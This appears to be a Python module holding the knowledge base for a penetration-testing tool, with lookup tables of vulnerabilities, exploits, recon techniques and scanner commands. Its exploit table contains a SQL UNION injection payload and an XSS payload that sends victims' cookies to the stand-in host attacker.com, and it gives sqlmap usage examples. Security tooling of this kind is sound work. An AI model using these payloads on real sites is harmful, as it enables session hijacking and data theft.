#!/usr/bin/env python3
"""
Knowledge Base
Comprehensive security knowledge repository with learning capabilities
"""

import json
import sqlite3
import logging
import requests
from typing import Dict, List, Optional, Any
from datetime import datetime, timedelta
from pathlib import Path
import hashlib
import pickle

class KnowledgeBase:
    def __init__(self, db_path: str = "knowledge_base.db"):
        self.logger = logging.getLogger(__name__)
        self.db_path = db_path
        self._initialize_database()
        self.vulnerability_database = self._load_vulnerability_database()
        self.exploit_database = self._load_exploit_database()
        self.technique_database = self._load_technique_database()
        self.tool_database = self._load_tool_database()
        
    def _initialize_database(self):
        """Initialize SQLite database for knowledge storage"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            # Vulnerabilities table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS vulnerabilities (
                    id TEXT PRIMARY KEY,
                    name TEXT,
                    description TEXT,
                    severity TEXT,
                    cve_id TEXT,
                    cwe_id TEXT,
                    owasp_category TEXT,
                    attack_vectors TEXT,
                    impact TEXT,
                    remediation TEXT,
                    vuln_references TEXT,
                    created_at TEXT,
                    updated_at TEXT
                )
            ''')
            
            # Exploits table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS exploits (
                    id TEXT PRIMARY KEY,
                    name TEXT,
                    vulnerability_id TEXT,
                    exploit_code TEXT,
                    payload TEXT,
                    requirements TEXT,
                    success_rate REAL,
                    difficulty TEXT,
                    exploit_references TEXT,
                    created_at TEXT,
                    updated_at TEXT
                )
            ''')
            
            # Techniques table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS techniques (
                    id TEXT PRIMARY KEY,
                    name TEXT,
                    category TEXT,
                    description TEXT,
                    steps TEXT,
                    tools TEXT,
                    indicators TEXT,
                    countermeasures TEXT,
                    mitre_id TEXT,
                    tech_references TEXT,
                    created_at TEXT,
                    updated_at TEXT
                )
            ''')
            
            # Tools table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS tools (
                    id TEXT PRIMARY KEY,
                    name TEXT,
                    category TEXT,
                    description TEXT,
                    usage TEXT,
                    installation TEXT,
                    parameters TEXT,
                    examples TEXT,
                    tool_references TEXT,
                    created_at TEXT,
                    updated_at TEXT
                )
            ''')
            
            # Learning history table
            cursor.execute('''
                CREATE TABLE IF NOT EXISTS learning_history (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    query TEXT,
                    result TEXT,
                    source TEXT,
                    confidence REAL,
                    timestamp TEXT
                )
            ''')
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            self.logger.error(f"Error initializing knowledge base database: {e}")
    
    def _load_vulnerability_database(self) -> Dict:
        """Load vulnerability knowledge"""
        return {
            'sql_injection': {
                'name': 'SQL Injection',
                'description': 'Injection of malicious SQL code into application queries',
                'severity': 'HIGH',
                'cwe_id': 'CWE-89',
                'owasp_category': 'A03:2021 - Injection',
                'attack_vectors': [
                    'Form inputs',
                    'URL parameters',
                    'HTTP headers',
                    'Cookies',
                    'File uploads'
                ],
                'types': [
                    'Error-based',
                    'Boolean-based blind',
                    'Time-based blind',
                    'Union-based',
                    'Stacked queries'
                ],
                'impact': [
                    'Data theft',
                    'Data manipulation',
                    'Authentication bypass',
                    'Privilege escalation',
                    'Remote code execution'
                ],
                'detection_techniques': [
                    'Error message analysis',
                    'Response time analysis',
                    'Boolean condition testing',
                    'Union query testing',
                    'Automated scanning'
                ],
                'remediation': [
                    'Use parameterized queries',
                    'Input validation and sanitization',
                    'Principle of least privilege',
                    'Regular security testing',
                    'Web application firewall'
                ]
            },
            'xss': {
                'name': 'Cross-Site Scripting',
                'description': 'Injection of malicious scripts into web applications',
                'severity': 'MEDIUM',
                'cwe_id': 'CWE-79',
                'owasp_category': 'A03:2021 - Injection',
                'types': [
                    'Reflected XSS',
                    'Stored XSS',
                    'DOM-based XSS',
                    'Mutation XSS',
                    'Self XSS'
                ],
                'attack_vectors': [
                    'Form inputs',
                    'URL parameters',
                    'HTTP headers',
                    'File uploads',
                    'DOM manipulation'
                ],
                'impact': [
                    'Session hijacking',
                    'Credential theft',
                    'Defacement',
                    'Malware distribution',
                    'Phishing attacks'
                ],
                'detection_techniques': [
                    'Payload injection',
                    'Response analysis',
                    'DOM inspection',
                    'Automated scanning',
                    'Manual testing'
                ],
                'remediation': [
                    'Output encoding',
                    'Input validation',
                    'Content Security Policy',
                    'HTTPOnly cookies',
                    'X-XSS-Protection header'
                ]
            },
            'csrf': {
                'name': 'Cross-Site Request Forgery',
                'description': 'Unauthorized commands transmitted from a user that the web application trusts',
                'severity': 'MEDIUM',
                'cwe_id': 'CWE-352',
                'owasp_category': 'A01:2021 - Broken Access Control',
                'attack_vectors': [
                    'Malicious websites',
                    'Email links',
                    'Social engineering',
                    'Malicious advertisements'
                ],
                'impact': [
                    'Unauthorized actions',
                    'Data modification',
                    'Account compromise',
                    'Financial fraud'
                ],
                'detection_techniques': [
                    'Token validation testing',
                    'Referer header analysis',
                    'Origin header analysis',
                    'SameSite cookie testing'
                ],
                'remediation': [
                    'CSRF tokens',
                    'SameSite cookies',
                    'Referer header validation',
                    'Double-submit cookies',
                    'Custom headers'
                ]
            }
        }
    
    def _load_exploit_database(self) -> Dict:
        """Load exploit knowledge"""
        return {
            'sql_injection_union': {
                'name': 'SQL Injection Union Attack',
                'vulnerability': 'sql_injection',
                'payload': "' UNION SELECT 1,2,3,4,5--",
                'description': 'Extract data using UNION queries',
                'requirements': [
                    'Union-based SQL injection vulnerability',
                    'Knowledge of column count',
                    'Database permissions'
                ],
                'steps': [
                    'Identify injection point',
                    'Determine column count',
                    'Find injectable columns',
                    'Extract database information',
                    'Extract sensitive data'
                ],
                'success_rate': 0.8,
                'difficulty': 'MEDIUM'
            },
            'xss_cookie_theft': {
                'name': 'XSS Cookie Theft',
                'vulnerability': 'xss',
                'payload': '<script>document.location="http://attacker.com/steal.php?cookie="+document.cookie</script>',
                'description': 'Steal user cookies via XSS',
                'requirements': [
                    'XSS vulnerability',
                    'External server to receive cookies',
                    'User interaction'
                ],
                'steps': [
                    'Identify XSS vulnerability',
                    'Craft cookie theft payload',
                    'Set up receiving server',
                    'Deliver payload to victim',
                    'Capture stolen cookies'
                ],
                'success_rate': 0.9,
                'difficulty': 'LOW'
            }
        }
    
    def _load_technique_database(self) -> Dict:
        """Load technique knowledge"""
        return {
            'subdomain_enumeration': {
                'name': 'Subdomain Enumeration',
                'category': 'Reconnaissance',
                'description': 'Discover subdomains of a target domain',
                'techniques': [
                    'DNS brute forcing',
                    'Certificate transparency logs',
                    'Search engine dorking',
                    'Passive DNS analysis',
                    'Zone transfer attempts'
                ],
                'tools': [
                    'subfinder',
                    'amass',
                    'sublist3r',
                    'gobuster',
                    'dnsrecon'
                ],
                'indicators': [
                    'DNS queries',
                    'Certificate requests',
                    'HTTP requests to subdomains'
                ],
                'countermeasures': [
                    'DNS monitoring',
                    'Rate limiting',
                    'Honeypots',
                    'Access logging'
                ]
            },
            'port_scanning': {
                'name': 'Port Scanning',
                'category': 'Reconnaissance',
                'description': 'Discover open ports and services',
                'techniques': [
                    'TCP SYN scan',
                    'TCP connect scan',
                    'UDP scan',
                    'Stealth scanning',
                    'Service version detection'
                ],
                'tools': [
                    'nmap',
                    'masscan',
                    'zmap',
                    'unicornscan'
                ],
                'indicators': [
                    'Connection attempts',
                    'Unusual traffic patterns',
                    'Multiple port probes'
                ],
                'countermeasures': [
                    'Firewall rules',
                    'Intrusion detection',
                    'Port knocking',
                    'Service hardening'
                ]
            }
        }
    
    def _load_tool_database(self) -> Dict:
        """Load tool knowledge"""
        return {
            'nmap': {
                'name': 'Nmap',
                'category': 'Network Scanner',
                'description': 'Network discovery and security auditing tool',
                'usage': 'Port scanning, service detection, OS fingerprinting',
                'installation': 'apt-get install nmap',
                'common_parameters': [
                    '-sS (SYN scan)',
                    '-sU (UDP scan)',
                    '-sV (Version detection)',
                    '-O (OS detection)',
                    '-A (Aggressive scan)',
                    '-p (Port specification)',
                    '-T (Timing template)'
                ],
                'examples': [
                    'nmap -sS -sV target.com',
                    'nmap -sU -p 53,161,162 target.com',
                    'nmap -A -T4 target.com'
                ]
            },
            'sqlmap': {
                'name': 'SQLMap',
                'category': 'SQL Injection Tool',
                'description': 'Automatic SQL injection and database takeover tool',
                'usage': 'SQL injection testing and exploitation',
                'installation': 'apt-get install sqlmap',
                'common_parameters': [
                    '-u (Target URL)',
                    '--data (POST data)',
                    '--cookie (HTTP Cookie)',
                    '--dbs (Enumerate databases)',
                    '--tables (Enumerate tables)',
                    '--dump (Dump table data)',
                    '--batch (Non-interactive mode)'
                ],
                'examples': [
                    'sqlmap -u "http://target.com/page.php?id=1"',
                    'sqlmap -u "http://target.com/login.php" --data="user=admin&pass=admin"',
                    'sqlmap -u "http://target.com/page.php?id=1" --dbs'
                ]
            }
        }
    
    def search_vulnerability(self, query: str) -> List[Dict]:
        """Search for vulnerability information"""
        results = []
        query_lower = query.lower()
        
        for vuln_id, vuln_data in self.vulnerability_database.items():
            if (query_lower in vuln_data['name'].lower() or 
                query_lower in vuln_data['description'].lower() or
                query_lower in vuln_id.lower()):
                results.append({
                    'id': vuln_id,
                    'relevance': self._calculate_relevance(query, vuln_data),
                    **vuln_data
                })
        
        # Sort by relevance
        results.sort(key=lambda x: x['relevance'], reverse=True)
        return results
    
    def search_exploit(self, vulnerability: str) -> List[Dict]:
        """Search for exploits for a specific vulnerability"""
        results = []
        
        for exploit_id, exploit_data in self.exploit_database.items():
            if (vulnerability.lower() in exploit_data.get('vulnerability', '').lower() or
                vulnerability.lower() in exploit_data.get('name', '').lower()):
                results.append({
                    'id': exploit_id,
                    **exploit_data
                })
        
        return results
    
    def search_technique(self, query: str) -> List[Dict]:
        """Search for technique information"""
        results = []
        query_lower = query.lower()
        
        for tech_id, tech_data in self.technique_database.items():
            if (query_lower in tech_data['name'].lower() or
                query_lower in tech_data['description'].lower() or
                query_lower in tech_id.lower()):
                results.append({
                    'id': tech_id,
                    'relevance': self._calculate_relevance(query, tech_data),
                    **tech_data
                })
        
        results.sort(key=lambda x: x['relevance'], reverse=True)
        return results
    
    def search_tool(self, query: str) -> List[Dict]:
        """Search for tool information"""
        results = []
        query_lower = query.lower()
        
        for tool_id, tool_data in self.tool_database.items():
            if (query_lower in tool_data['name'].lower() or
                query_lower in tool_data['description'].lower() or
                query_lower in tool_id.lower()):
                results.append({
                    'id': tool_id,
                    'relevance': self._calculate_relevance(query, tool_data),
                    **tool_data
                })
        
        results.sort(key=lambda x: x['relevance'], reverse=True)
        return results
    
    def _calculate_relevance(self, query: str, data: Dict) -> float:
        """Calculate relevance score for search results"""
        score = 0.0
        query_words = query.lower().split()
        
        # Check name match
        name = data.get('name', '').lower()
        for word in query_words:
            if word in name:
                score += 2.0
        
        # Check description match
        description = data.get('description', '').lower()
        for word in query_words:
            if word in description:
                score += 1.0
        
        # Check other fields
        for key, value in data.items():
            if isinstance(value, str):
                for word in query_words:
                    if word in value.lower():
                        score += 0.5
            elif isinstance(value, list):
                for item in value:
                    if isinstance(item, str):
                        for word in query_words:
                            if word in item.lower():
                                score += 0.3
        
        return score
    
    def learn_from_scan(self, scan_results: Dict):
        """Learn from scan results and update knowledge base"""
        try:
            vulnerabilities = scan_results.get('vulnerabilities', [])
            
            for vuln in vulnerabilities:
                self._update_vulnerability_knowledge(vuln)
            
            # Log learning event
            self._log_learning_event('scan_results', scan_results)
            
        except Exception as e:
            self.logger.error(f"Error learning from scan: {e}")
    
    def _update_vulnerability_knowledge(self, vulnerability: Dict):
        """Update vulnerability knowledge based on findings"""
        try:
            vuln_type = vulnerability.get('type', '').lower()
            
            if vuln_type in self.vulnerability_database:
                # Update existing knowledge
                existing = self.vulnerability_database[vuln_type]
                
                # Update attack vectors if new ones found
                new_vector = vulnerability.get('attack_vector')
                if new_vector and new_vector not in existing.get('attack_vectors', []):
                    existing['attack_vectors'].append(new_vector)
                
                # Update impact if new impact found
                new_impact = vulnerability.get('impact')
                if new_impact and new_impact not in existing.get('impact', []):
                    existing['impact'].append(new_impact)
            
            # Save to database
            self._save_vulnerability_to_db(vulnerability)
            
        except Exception as e:
            self.logger.error(f"Error updating vulnerability knowledge: {e}")
    
    def _save_vulnerability_to_db(self, vulnerability: Dict):
        """Save vulnerability to database"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            vuln_id = vulnerability.get('id', hashlib.md5(str(vulnerability).encode()).hexdigest())
            
            cursor.execute('''
                INSERT OR REPLACE INTO vulnerabilities 
                (id, name, description, severity, cve_id, cwe_id, owasp_category, 
                 attack_vectors, impact, remediation, vuln_references, created_at, updated_at)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (
                vuln_id,
                vulnerability.get('name', ''),
                vulnerability.get('description', ''),
                vulnerability.get('severity', ''),
                vulnerability.get('cve_id', ''),
                vulnerability.get('cwe_id', ''),
                vulnerability.get('owasp_category', ''),
                json.dumps(vulnerability.get('attack_vectors', [])),
                json.dumps(vulnerability.get('impact', [])),
                json.dumps(vulnerability.get('remediation', [])),
                json.dumps(vulnerability.get('references', [])),
                datetime.now().isoformat(),
                datetime.now().isoformat()
            ))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            self.logger.error(f"Error saving vulnerability to database: {e}")
    
    def _log_learning_event(self, event_type: str, data: Any):
        """Log learning event to database"""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO learning_history (query, result, source, confidence, timestamp)
                VALUES (?, ?, ?, ?, ?)
            ''', (
                event_type,
                json.dumps(data, default=str),
                'scan_results',
                0.8,
                datetime.now().isoformat()
            ))
            
            conn.commit()
            conn.close()
            
        except Exception as e:
            self.logger.error(f"Error logging learning event: {e}")
    
    def get_recommendations(self, context: Dict) -> List[str]:
        """Get recommendations based on context"""
        recommendations = []
        
        target_type = context.get('target_type', 'web')
        current_phase = context.get('current_phase', 'reconnaissance')
        findings = context.get('findings', [])
        
        if current_phase == 'reconnaissance':
            recommendations.extend([
                'Perform comprehensive subdomain enumeration',
                'Conduct port scanning to identify services',
                'Fingerprint web technologies',
                'Search for exposed files and directories',
                'Analyze SSL/TLS configuration'
            ])
        
        elif current_phase == 'vulnerability_assessment':
            recommendations.extend([
                'Test for OWASP Top 10 vulnerabilities',
                'Perform automated vulnerability scanning',
                'Test for business logic flaws',
                'Check for security misconfigurations',
                'Analyze authentication mechanisms'
            ])
        
        elif current_phase == 'exploitation':
            high_severity_vulns = [f for f in findings if f.get('severity') in ['HIGH', 'CRITICAL']]
            if high_severity_vulns:
                recommendations.extend([
                    'Prioritize exploitation of critical vulnerabilities',
                    'Develop proof of concept exploits',
                    'Test for privilege escalation opportunities',
                    'Explore lateral movement possibilities'
                ])
        
        return recommendations
    
    async def research_online(self, query: str) -> Dict:
        """Research information online from security sources"""
        try:
            # This would integrate with various security APIs and sources
            # For now, return basic structure
            return {
                'query': query,
                'sources': [
                    'MITRE CVE Database',
                    'OWASP Knowledge Base',
                    'NIST Vulnerability Database',
                    'Exploit Database'
                ],
                'results': [],
                'timestamp': datetime.now().isoformat()
            }
        except Exception as e:
            self.logger.error(f"Error researching online: {e}")
            return {'error': f'Could not research {query}'}
    
    def export_knowledge(self, format: str = 'json') -> str:
        """Export knowledge base in specified format"""
        try:
            knowledge = {
                'vulnerabilities': self.vulnerability_database,
                'exploits': self.exploit_database,
                'techniques': self.technique_database,
                'tools': self.tool_database,
                'exported_at': datetime.now().isoformat()
            }
            
            if format.lower() == 'json':
                return json.dumps(knowledge, indent=2)
            else:
                return str(knowledge)
                
        except Exception as e:
            self.logger.error(f"Error exporting knowledge: {e}")
            return '{}'